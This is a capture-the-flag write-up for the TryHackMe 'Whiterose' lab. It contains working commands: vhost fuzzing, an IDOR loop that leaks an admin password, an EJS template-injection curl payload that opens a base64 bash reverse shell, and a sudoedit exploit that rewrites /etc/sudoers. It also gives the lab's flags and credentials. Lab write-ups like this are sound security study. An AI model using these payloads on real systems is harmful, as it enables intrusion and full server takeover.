# TryHackMe — Whiterose

> Mr. Robot's "409 Conflict". A second vhost hides the real admin panel; an IDOR in the chat leaks the admin's password; then an outdated EJS turns a password-reset form into RCE, and an outdated sudo turns a single harmless-looking `sudoedit` rule into root. The flags spell it out: *always update your dependencies… and your packages.*

Starting creds (given): `Olivia Cortez:olivi8`

## Recon

```bash
nmap -sS -T4 -p- --min-rate 1000 -Pn <target-ip>
nmap -sV -sC -p 22,80 <target-ip>
```

```
22/tcp  OpenSSH 7.6p1 Ubuntu
80/tcp  nginx 1.14.0 (Ubuntu)
```

Port 80 is a 57-byte stub that redirects to `cyprusbank.thm`, which is a maintenance page. The app is on a vhost, so fuzz for subdomains:

```bash
echo '<target-ip> cyprusbank.thm' | sudo tee -a /etc/hosts
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://cyprusbank.thm/ -H "Host: FUZZ.cyprusbank.thm" -ac -t 50
```

```
www      [200]
admin    [302]   <-- Express app, redirects to /login
```

```bash
echo '<target-ip> admin.cyprusbank.thm' | sudo tee -a /etc/hosts
```

`admin.cyprusbank.thm` is an **Express** app (`X-Powered-By: Express`, `connect.sid` cookie). Log in with the given support-agent creds — Olivia already has access to the admin panel (Home / Search / Settings / Messages).

---

## IDOR → admin password

`/messages` redirects to `/messages/?c=5`. That `c` is a direct object reference, and the chat history is **cumulative** — lower/higher values expose more of the staff conversation:

```bash
# log in as Olivia
curl -s -c j.txt -d "username=Olivia Cortez&password=olivi8" http://admin.cyprusbank.thm/login

for c in $(seq 1 12); do
  echo "== c=$c ==";
  curl -s -b j.txt "http://admin.cyprusbank.thm/messages/?c=$c" | sed 's/<[^>]*>/ /g' | grep ' : ';
done
```

At `c=8/9` the admin pastes her password to the "DEV TEAM":

```
Gayle Bev: Of course! My password is 'p~]P@5!6;rs558:q'
DEV TEAM:  Thanks Gayle, can you share your credentials? We need privileged admin account for testing
```

**Admin creds: `Gayle Bev` : `p~]P@5!6;rs558:q`**

> The password has shell-special chars (`!` triggers history expansion in bash/zsh). Send it with `curl --data-urlencode` inside **single quotes**:

```bash
curl -s -c g.txt \
  --data-urlencode 'username=Gayle Bev' \
  --data-urlencode 'password=p~]P@5!6;rs558:q' \
  http://admin.cyprusbank.thm/login
```

---

## Tyrell Wellick's phone number

As admin, `/search` lists every customer with Name / Balance / Phone (the form param is `name`, not `q`):

```bash
curl -s -b g.txt "http://admin.cyprusbank.thm/search?name=Tyrell" \
  | sed 's/<[^>]*>/ /g' | grep -iA2 'Tyrell Wellick'
```

```
Tyrell Wellick   $20.855.900.000   842-029-5701
```

**Q: Tyrell Wellick's phone number → `842-029-5701`**

---

## Foothold — EJS SSTI (CVE-2022-29078)

The `/settings` page changes a customer's password and echoes `Password updated to '<password>'`. Every visible field — `name`, `password`, the chat `text`, the search `name` — came back **HTML-escaped** (EJS `<%= %>`), so there's no reflected template injection. Dead end on the surface.

The real sink is invisible: the handler passes the **entire POST body** into `res.render()`, so body keys become EJS *options*. EJS splices the `outputFunctionName` option straight into the compiled template function — set it and you inject JavaScript that runs at render time. The option is nested under `settings[view options][outputFunctionName]`, which is why no field ever "reflected".

Listener:

```bash
nc -lvnp 4445
```

Fire the SSTI with a base64'd bash reverse shell (keeps quoting clean):

```bash
LHOST=<your-vpn-ip>; LPORT=4445
B64=$(echo -n "bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1" | base64 -w0)

curl -s -b g.txt \
  --data 'name=a' --data 'password=b' \
  --data-urlencode "settings[view%20options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('echo $B64|base64 -d|bash');//" \
  http://admin.cyprusbank.thm/settings
```

> `view%20options` — the EJS option key literally contains a space ("view options"); encode it as `%20`. The `//` comments out the rest of the generated line.

Shell lands as **`web`**:

```bash
id   # uid=1001(web) gid=1001(web) groups=1001(web)
cat /home/web/user.txt
```

**user.txt → `THM{4lways_upd4te_uR_d3p3nd3nc!3s}`**

---

## Privesc — sudoedit EDITOR injection (CVE-2023-22809)

```bash
sudo -l
```

```
(root) NOPASSWD: sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

`sudoedit` honours `$EDITOR`/`$SUDO_EDITOR`, and on a vulnerable sudo (≤ 1.9.12p1) you can append `--` plus **any** root-owned file; the editor then opens it as root. Edit `/etc/sudoers` to grant yourself everything.

Upgrade to a TTY first (vi needs one):

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z  →  on attacker: stty raw -echo; fg  →  Enter twice
export TERM=xterm
```

Trigger it:

```bash
export EDITOR="vi -- /etc/sudoers"
sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

In vi (now editing `/etc/sudoers` as root), append:

```
web ALL=(ALL) NOPASSWD:ALL
```

Save (`:wq`, then `:q!` for the second buffer), then:

```bash
sudo -i
id            # uid=0(root)
cat /root/root.txt
```

**root.txt → `THM{4nd_uR_p4ck4g3s}`**

> First tried adding `toor::0:0:root:/root:/bin/bash` to `/etc/passwd` for an empty-password root — PAM rejected it (`nullok` not set on `su`). The `/etc/sudoers` route is cleaner and avoids password hashes entirely.

---

## Takeaways

- **Two vhosts.** Always fuzz `Host:` — the whole app lived on a subdomain the IP never hinted at.
- **IDOR on a sequential `?c=`** leaked an admin password that staff pasted into a "support" chat. Sequential identifiers + chat history = credential disclosure.
- **The injection sink wasn't a visible field.** When every reflected value is escaped, look at where user input flows into *framework internals* — here the whole POST body became EJS render options, and `outputFunctionName` is executed, not printed. (EJS < 3.1.7, CVE-2022-29078.)
- **One narrow `sudoedit` NOPASSWD rule was still game over** because of an unpatched sudo (CVE-2023-22809): `$EDITOR` + `--` opens any file as root. Patch sudo; pin `editor` with a hard path if you must allow `sudoedit`.
- Credential reuse theme throughout (`hannah`-style): the password in the chat was the real admin password, no cracking needed.
